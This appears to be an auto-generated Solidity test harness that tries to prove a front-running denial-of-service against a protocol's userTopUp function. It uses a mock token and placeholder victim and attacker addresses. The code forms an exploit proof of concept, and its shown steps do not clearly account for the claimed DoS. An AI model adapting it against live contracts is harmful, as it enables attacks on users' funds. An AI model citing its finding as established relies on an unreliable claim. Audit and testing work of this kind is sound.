// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9111_L10b1b2_r3 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        mockToken.mint(ATTACKER, 1000e18);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setup();

        // Probe before: victim dust userTopUp succeeds
        vm.prank(VICTIM);
        bool okBefore = _probe(
            "userTopUp_dust",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), 1e18)
        );
        assertTrue(okBefore, "before probe failed");

        // Attacker attempts to front-run a permit on the token (token has no permit)
        vm.prank(ATTACKER);
        (bool permitOk,) = address(mockToken).call(
            abi.encodeWithSignature(
                "permit(address,address,uint256,uint256,uint8,bytes32,bytes32)",
                VICTIM,
                address(blueprint),
                1e18,
                block.timestamp + 100,
                27,
                bytes32(0),
                bytes32(0)
            )
        );
        permitOk; // ignored; token has no permit

        // Attacker makes a state-changing call into the protocol
        vm.prank(ATTACKER);
        blueprint.userTopUp(address(mockToken), 1e18);

        // Probe after: fresh victim userTopUp
        vm.prank(VICTIM);
        bool okAfter = _probe(
            "userTopUp_dust",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), 2e18)
        );

        // Assert DoS: victim's fresh top-up must now revert
        assertFalse(okAfter, "DoS not achieved: userTopUp still works");
    }
}
